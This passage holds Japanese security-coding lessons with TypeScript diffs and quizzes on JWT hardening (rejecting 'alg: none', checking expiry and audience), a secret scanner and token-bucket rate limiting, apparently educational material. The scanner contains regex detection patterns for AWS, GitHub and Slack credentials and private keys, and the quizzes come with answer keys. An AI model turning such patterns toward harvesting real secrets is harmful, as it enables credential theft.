    Q("<code>timingSafeEqual</code> の前に長さを確認する理由は？", ["長さが違うと例外を投げるから", "速くするため", "仕様で決まっているから", "不要"],
      "長さ自体は秘密ではないので、先に比べてよい。"),
    Q("<code>jwt.decode()</code>（検証なしで中身を読む関数）を認可に使うと？", ["誰でも好きな中身のトークンを作れるので、なりすまされる", "問題ない", "速くなる", "期限が確認される"],
      "decode と verify の取り違えは、実際によくある事故。"),
  ])

S(id=214, project="jwt", title="alg を固定する", goal="alg: none 攻撃を防ぐ",
  points=[
    "JWT の仕様には <code>alg: \"none\"</code>（署名なし）がある。ヘッダの alg に従って検証を切り替えるライブラリは、これで署名の確認を飛ばされた。",
    "RS256 の公開鍵を HS256 の秘密鍵として使わせる攻撃もある（アルゴリズムの混同）。",
    "対策：<b>受け付ける alg をこちらで決めて</b>、ヘッダがそれ以外なら拒否する。ライブラリでも <code>algorithms: [\"HS256\"]</code> のように必ず指定する。"
  ],
  lang="ts", full="jwt",
  code=r'''export function verify(token: string, secret: Buffer, want: Expect): Claims {
  const parts = token.split(".");
  if (parts.length !== 3) throw new JwtError("malformed");
  const [head, body, sig] = parts;

+  const header = JSON.parse(fromB64url(head).toString("utf8"));
+  if (header.alg !== "HS256") throw new JwtError("unexpected alg");

  // 署名の検証（前のステージ）...
}

// ライブラリ（jose）の場合も、必ず指定する
//   await jwtVerify(token, key, { algorithms: ["HS256"], issuer, audience });''',
  quiz=[
    Q("<code>{\"alg\":\"none\"}</code> のヘッダで、署名が空のトークンは？", ["unexpected alg で拒否される", "署名なしで通る", "bad signature", "expired"],
      "ヘッダの alg を信じて処理を変えないことが大事。"),
    Q("alg の確認を、署名の検証より先にする理由は？", ["ヘッダの値で検証の方法が変わってしまうのを防ぐため", "速いから", "順番は関係ない", "仕様で決まっているから"],
      "検証の方法は、トークンではなくサーバーの設定で決める。"),
    Q("ライブラリで <code>algorithms</code> を指定し忘れると？", ["ライブラリやバージョンによっては、想定外の alg を受け付けてしまう", "必ずエラーになる", "必ず安全", "速くなる"],
      "既定値に頼らず明示する。"),
  ])

S(id=215, project="jwt", title="期限・発行者・対象", goal="exp・nbf・iss・aud を確認する",
  points=[
    "署名が正しくても、<b>期限切れ</b>（exp）・<b>まだ有効でない</b>（nbf）・<b>別の発行者</b>（iss）・<b>別のサービス向け</b>（aud）なら拒否する。",
    "サーバー同士の時計のずれを、少しだけ許す（leeway：30 秒など）。",
    "aud を確認しないと、同じ認証サーバーが別のサービス向けに出したトークンを使い回される。"
  ],
  lang="ts", full="jwt",
  code=r'''type Expect = { iss: string; aud: string; now?: number; leeway?: number };

// 署名を確認した後で
+const c = JSON.parse(fromB64url(body).toString("utf8")) as Claims;
+const now = want.now ?? Math.floor(Date.now() / 1000);
+const leeway = want.leeway ?? 30;
+if (typeof c.exp !== "number" || now > c.exp + leeway) throw new JwtError("expired");
+if (c.nbf !== undefined && now + leeway < c.nbf) throw new JwtError("not yet valid");
+if (c.iss !== want.iss) throw new JwtError("bad issuer");
+if (c.aud !== want.aud) throw new JwtError("bad audience");
+return c;''',
  quiz=[
    Q("exp が 1000、now が 1029、leeway 30 のとき？", ["通る（1029 は 1030 以下）", "expired", "not yet valid", "bad audience"],
      "now > exp + leeway のときだけ拒否。"),
    Q("<code>typeof c.exp !== \"number\"</code> も確認する理由は？", ["exp のないトークンを、無期限として通さないため", "TypeScript の都合", "速くするため", "不要"],
      "undefined との比較は常に false になり、確認をすり抜けてしまう。"),
    Q("aud を確認しないと起きうることは？", ["別のサービス向けのトークンで、このサービスに入られる", "期限が延びる", "署名が壊れる", "何も起きない"],
      "同じ認証サーバーを複数のサービスで使っているときに起きる。"),
  ])

# ── シークレットスキャナ ──
S(id=221, project="scan", title="形の決まった秘密を探す", goal="正規表現のルール",
  points=[
    "<code>node scan.ts &lt;フォルダ&gt;</code> で、コードに混ざった鍵やトークンを見つけ、見つかったら終了コード 1 にする（CI や pre-commit で止める）。",
    "AWS のアクセスキー（<code>AKIA</code> + 16 文字）、GitHub のトークン（<code>ghp_</code> など）、秘密鍵のヘッダ（<code>-----BEGIN ... PRIVATE KEY-----</code>）は形が決まっている。",
    "<code>\\b</code>（単語の境界）で、長い文字列の一部に偶然一致するのを防ぐ。"
  ],
  lang="ts", full="scan",
  code=r'''+const RULES: { name: string; re: RegExp }[] = [
+  { name: "AWS アクセスキー", re: /\b(AKIA|ASIA)[0-9A-Z]{16}\b/ },
+  { name: "GitHub トークン", re: /\bgh[pousr]_[A-Za-z0-9]{36}\b/ },
+  { name: "秘密鍵", re: /-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/ },
+  { name: "Slack トークン", re: /\bxox[abpr]-[A-Za-z0-9-]{10,}\b/ },
+];

+export type Finding = { file: string; line: number; rule: string; preview: string };''',
  quiz=[
    Q("<code>AKIA</code> と <code>ASIA</code> の違いは？", ["AKIA は長期のアクセスキー、ASIA は一時的な認証情報（STS）", "リージョン", "同じ", "古い形と新しい形"],
      "ASIA は期限付きだが、漏れれば期限までは使える。"),
    Q("GitHub のトークンに <code>ghp_</code> のような接頭辞がある利点は？", ["スキャナが誤検知なく見つけやすい", "短くできる", "暗号化される", "期限が付く"],
      "GitHub は公開リポジトリに push されたトークンを自動で見つけて無効にしている。"),
    Q("<code>\\b</code> を付けない <code>/AKIA[0-9A-Z]{16}/</code> の問題は？", ["もっと長い英数字の一部にも一致して、誤検知が増える", "見つけられない", "遅い", "問題ない"],
      "誤検知が多いと、みんなスキャナを無視するようになる。"),
  ])

S(id=222, project="scan", title="ランダムさで探す", goal="エントロピー",
  points=[
    "形の決まっていない秘密（社内 API のキーなど）は、<b>ランダムさ</b>で見つける。シャノンのエントロピー：文字の出現の偏りが少ないほど大きい（1 文字あたりのビット数）。",
    "英単語の並びは小さく（3 前後）、ランダムなキーは大きい（4 以上）。",
    "全部の文字列に使うと誤検知が多いので、<code>secret = \"...\"</code> のような<b>代入</b>に絞る。"
  ],
  lang="ts", full="scan",
  code=r'''+export function entropy(s: string): number {
+  const n = new Map<string, number>();
+  for (const ch of s) n.set(ch, (n.get(ch) ?? 0) + 1);
+  let h = 0;
+  for (const c of n.values()) {
+    const p = c / s.length;
+    h -= p * Math.log2(p);
+  }
+  return h;
+}

+const ASSIGN = /(?:secret|token|password|api_?key)\w*\s*[:=]\s*["']([^"']{16,})["']/i;

// entropy("aaaaaaaa")             → 0
// entropy("abcd")                 → 2
// entropy("q8Zr3LxT9vNw2KpB7mYc") → 4.3 くらい''',
  quiz=[
    Q("<code>entropy(\"abcd\")</code> が 2 になる理由は？", ["4 種類の文字が同じ回数ずつ出るので、1 文字あたり log2(4) = 2 ビット", "4 文字だから", "a と d の差", "偶然"],
      "全部同じ文字なら 0。"),
    Q("<code>password = \"please_change_me_please\"</code> は検出される？", ["されない（エントロピーが 3.5 以下）", "される", "パスワードは必ず検出", "エラー"],
      "同じ文字が多く、ランダムではない。"),
    Q("代入の形に絞る理由は？", ["ハッシュ値や UUID など、秘密ではないランダムな文字列の誤検知を減らすため", "速くするため", "正規表現が簡単だから", "仕様"],
      "精度と見逃しのバランスを取る。"),
  ])

S(id=223, project="scan", title="フォルダをたどる", goal="ジェネレータで再帰的に",
  points=[
    "<code>function*</code> のジェネレータで、見つけたファイルを 1 つずつ返す（<code>yield*</code> でサブフォルダに任せる）。",
    "<code>node_modules</code>・<code>.git</code>・<code>dist</code> は飛ばす。大きいファイルとバイナリ（NUL のバイトを含む）も飛ばす。",
    "見つけた値は先頭の 4 文字以外を <code>*</code> にして表示する。スキャナの出力（CI のログ）から秘密が広がらないように。"
  ],
  lang="ts", full="scan",
  code=r'''+const SKIP = new Set(["node_modules", ".git", "dist"]);
+export function* walk(dir: string): Generator<string> {
+  for (const e of readdirSync(dir, { withFileTypes: true })) {
+    if (SKIP.has(e.name)) continue;
+    const p = join(dir, e.name);
+    if (e.isDirectory()) yield* walk(p);
+    else if (e.isFile() && statSync(p).size < 1_000_000) yield p;
+  }
+}

+const mask = (s: string) => s.slice(0, 4) + "*".repeat(Math.max(0, s.length - 4));

export function scanDir(root: string): Finding[] {
  const all: Finding[] = [];
  for (const p of walk(root)) {
    const buf = readFileSync(p);
+    if (buf.includes(0)) continue; // NUL があればバイナリとみなす
    all.push(...scanText(relative(root, p), buf.toString("utf8")));
  }
  return all;
}''',
  quiz=[
    Q("<code>yield* walk(p)</code> の意味は？", ["サブフォルダのジェネレータが返す値を、そのまま全部返す", "walk を 1 回だけ呼ぶ", "配列を返す", "非同期にする"],
      "再帰的に、深い場所のファイルも順番に出てくる。"),
    Q("node_modules を飛ばす理由は？", ["自分のコードではなく、量が多く誤検知も多いから", "読めないから", "秘密は絶対にないから", "仕様"],
      "依存の問題は npm audit など別の道具で見る。"),
    Q("<code>mask(\"AKIAABCDEFGHIJKLMNOP\")</code> は？", ["AKIA****************", "****************MNOP", "AKIAABCDEFGHIJKLMNOP", "********************"],
      "どの種類の鍵かはわかるが、値そのものは出さない。"),
  ])

S(id=224, project="scan", title="例外の指定と CI", goal="終了コードと allow のコメント",
  points=[
    "テスト用のダミーの鍵など、わざと置いているものは、行に <code>secret-scan:allow</code> を書いて例外にする（理由も一緒に書く）。",
    "結果は <code>ファイル:行  ルール  伏せた値</code> の形で出し、見つかったら終了コード 1。",
    "CI で PR ごとに走らせる。さらに pre-commit のフックで、コミットの前に止めるのが一番安い（漏れる前に気づける）。"
  ],
  lang="ts", full="scan",
  code=r'''export function scanText(file: string, text: string): Finding[] {
  const out: Finding[] = [];
  text.split("\n").forEach((line, i) => {
+    if (line.includes("secret-scan:allow")) return;
    for (const r of RULES) {
      const m = r.re.exec(line);
      if (m) out.push({ file, line: i + 1, rule: r.name, preview: mask(m[0]) });
    }
    // エントロピーの確認...
  });
  return out;
}

+if (import.meta.main) {
+  const found = scanDir(process.argv[2] ?? ".");
+  for (const f of found) console.log(`${f.file}:${f.line}  ${f.rule}  ${f.preview}`);
+  process.exitCode = found.length ? 1 : 0;
+}

// $ node scan.ts .
// src/bad.ts:2  AWS アクセスキー  AKIA****************
// $ echo $?
// 1''',
  quiz=[
    Q("<code>import.meta.main</code> の役割は？", ["このファイルを直接実行したときだけ、CLI として動かす（テストから import したときは動かない）", "メイン関数の宣言", "ES モジュールの判定", "非同期の開始"],
      "新しい Node（22.18 以降、24）で使える。Python の if __name__ == \"__main__\" と同じ。"),
    Q("CI でスキャナが終了コード 1 を返すと？", ["ジョブが失敗し、マージを止められる", "警告だけ出る", "自動で直す", "何も起きない"],
      "CLI の終了コードは、自動化の約束事。"),
    Q("このスキャナが見つけられないのは？", ["過去のコミットにだけ残っている秘密", "今のファイルの AWS キー", "今のファイルの秘密鍵", "代入されたランダムな文字列"],
      "履歴まで見るには git log -p を読む必要がある（gitleaks などはできる）。"),
  ])

# ── レート制限 ──
S(id=231, project="rate", title="トークンバケット", goal="レート制限の代表的な方法",
  points=[
    "<b>固定ウィンドウ</b>（1 分に 100 回）は簡単だが、境目で 2 倍通る（0:59 に 100 回 + 1:00 に 100 回）。",
    "<b>トークンバケット</b>：容量 N のバケツに、毎秒 r 個ずつトークンが補充される。1 リクエストで 1 個使い、なければ拒否。短い集中（バースト）を N まで許しつつ、平均を r に抑える。",
    "テストしやすいように、今の時刻は引数で受け取る（<code>Date.now()</code> を中で呼ばない）。"
  ],
  lang="ts", full="ratelimit",
  code=r'''+export class TokenBucket {
+  private readonly capacity: number;
+  private readonly refill: number;  // 1 秒あたりの補充数
+  private tokens: number;
+  private last: number;
+  constructor(capacity: number, refill: number, now: number) {
+    this.capacity = capacity;
+    this.refill = refill;
+    this.tokens = capacity;
+    this.last = now;
+  }
+}

// 容量 3・毎秒 1 個 の場合
//   0 秒: 3 回まで通る、4 回目は拒否
//   1 秒後: 1 個補充されて 1 回通る''',
  quiz=[
    Q("固定ウィンドウ（1 分 100 回）の弱点は？", ["ウィンドウの境目の前後で、短時間に 200 回通ってしまう", "遅い", "実装できない", "メモリを使いすぎる"],
      "スライディングウィンドウやトークンバケットで和らげる。"),
    Q("容量 10・毎秒 1 個のバケツで、10 秒何もしなかった後は？", ["10 回すぐに通り、その後は毎秒 1 回", "1 回だけ通る", "20 回通る", "すべて拒否"],
      "容量（10）より多くはたまらない。"),
    Q("時刻を引数で受け取る理由は？", ["テストで時間を自由に進められるから", "速いから", "Date.now が使えないから", "仕様"],
      "実際に何秒も待つテストは遅く、不安定になる。"),
  ])

S(id=232, project="rate", title="来たときに補充する", goal="タイマーを使わない計算",
  points=[
    "バケツごとにタイマーで補充すると、利用者が多いと重くなる。リクエストが<b>来たときに</b>、前回からの経過時間ぶんをまとめて補充する。",
    "補充は <code>Math.min(capacity, ...)</code> で上限を付ける。",
    "拒否したときは、あと何秒で 1 個たまるか（<code>retryAfter</code>）も返す。"
  ],
  lang="ts", full="ratelimit",
  code=r'''+take(now: number): { ok: boolean; retryAfter: number; remaining: number } {
+  this.tokens = Math.min(this.capacity,
+    this.tokens + ((now - this.last) / 1000) * this.refill);
+  this.last = now;
+  if (this.tokens >= 1) {
+    this.tokens -= 1;
+    return { ok: true, retryAfter: 0, remaining: Math.floor(this.tokens) };
+  }
+  return { ok: false, retryAfter: Math.ceil((1 - this.tokens) / this.refill), remaining: 0 };
+}''',
  quiz=[
    Q("毎秒 0.5 個の補充で、トークンが 0 のときの retryAfter は？", ["2 秒", "0.5 秒", "1 秒", "5 秒"],
      "(1 - 0) / 0.5 = 2。"),
    Q("<code>Math.min(this.capacity, ...)</code> がないと？", ["長く使わなかった人が、大量にまとめてリクエストできてしまう", "動かない", "遅くなる", "変わらない"],
      "上限があるから、バーストを容量までに抑えられる。"),
    Q("トークンが 0.7 個のときのリクエストは？", ["拒否（1 個に満たない）", "通る", "半分だけ通る", "エラー"],
      "トークンは小数でたまっていくが、使うのは 1 個ずつ。"),
  ])

S(id=233, project="rate", title="Express のミドルウェアにする", goal="429・Retry-After・RateLimit ヘッダ",
  points=[
    "キー（IP やユーザー）ごとにバケツを Map で持つ。",
    "拒否するときは <b>429 Too Many Requests</b> と <code>Retry-After</code>（秒）を返す。行儀のよいクライアントは待ってから再送する。",
    "<code>RateLimit-Limit</code> と <code>RateLimit-Remaining</code> で、残りの回数も伝える。"
  ],
  lang="ts", full="ratelimit",
  code=r'''+export function rateLimit(o: Opts) {
+  const buckets = new Map<string, TokenBucket>();
+  const now = o.now ?? Date.now;
+  const mw = (req: Request, res: Response, next: NextFunction) => {
+    const k = o.key(req), t = now();
+    let b = buckets.get(k);
+    if (!b) { b = new TokenBucket(o.capacity, o.refill, t); buckets.set(k, b); }
+    const r = b.take(t);
+    res.set("RateLimit-Limit", String(o.capacity));
+    res.set("RateLimit-Remaining", String(r.remaining));
+    if (!r.ok) {
+      res.set("Retry-After", String(r.retryAfter));
+      return res.status(429).json({ error: "too many requests" });
+    }
+    next();
+  };
+  return Object.assign(mw, { size: () => buckets.size }); // テスト用に数を見られるように
+}

// ログインだけ厳しく
// app.post("/login", rateLimit({ capacity: 5, refill: 1 / 60, key: byUserOrIp }), login);''',
  quiz=[
    Q("容量 2 のとき、3 回続けて POST すると？", ["200, 200, 429", "200, 200, 200", "429, 429, 429", "200, 429, 429"],
      "3 回目でトークンがなくなる。"),
    Q("<code>refill: 1 / 60</code> の意味は？", ["1 分に 1 個補充", "1 秒に 60 個", "60 秒で満タン", "1 時間に 1 個"],
      "ログインは、普通の利用ではほとんど連続しないので厳しくしてよい。"),
    Q("このメモリの Map を使う方法で、サーバーが 3 台あると？", ["台ごとに別々に数えるので、合計で 3 倍まで通る", "正しく数えられる", "動かない", "1 台分になる"],
      "厳密にするには Redis などで共有する。"),
  ])

S(id=234, project="rate", title="キーの選び方と掃除", goal="本当の IP・メモリを増やさない",
  points=[
    "ログイン中はユーザー ID、それ以外は IP をキーにする。",
    "ALB などの<b>プロキシの後ろ</b>では、<code>req.ip</code> がプロキシの IP になり、全員が同じキーになる。<code>app.set(\"trust proxy\", 1)</code> で X-Forwarded-For を使う。ただし信頼するプロキシの数を正しく設定しないと、利用者が X-Forwarded-For を偽って制限を逃れられる。",
    "満タンに戻ったバケツは捨てる（いないのと同じ）。<code>setInterval</code> の掃除に <code>unref()</code> を付けて、プロセスの終了を妨げないようにする。"
  ],
  lang="ts", full="ratelimit",
  code=r'''+export const byUserOrIp = (req: Request): string => {
+  const uid = (req as Request & { userId?: number }).userId;
+  return uid !== undefined ? `u:${uid}` : `ip:${req.ip}`;
+};

// ALB の後ろ（プロキシ 1 段）
+// app.set("trust proxy", 1);

// rateLimit の中で、満タンのバケツを定期的に捨てる
+const sweep = setInterval(() => {
+  const t = now();
+  for (const [k, b] of buckets) if (b.full(t)) buckets.delete(k);
+}, 60_000);
+sweep.unref();''',
  quiz=[
    Q("ALB の後ろで trust proxy を設定し忘れると？", ["全員が ALB の IP に見えて、1 人の制限で全員が 429 になる", "正しく動く", "IP が取れずエラー", "制限が効かない"],
      "逆に設定しすぎると、偽の X-Forwarded-For を信じてしまう。"),
    Q("満タンのバケツを捨ててよい理由は？", ["次に来たとき新しく作るバケツも満タンなので、結果が同じだから", "古いから", "メモリが足りないから", "仕様"],
      "これで、一度来ただけの大量の IP でメモリが増え続けるのを防げる。"),
    Q("<code>sweep.unref()</code> の意味は？", ["このタイマーだけが残っていても、プロセスが終了できるようにする", "タイマーを止める", "1 回だけ実行する", "速くする"],
      "テストが終わらない、といった問題を防ぐ。"),
  ])
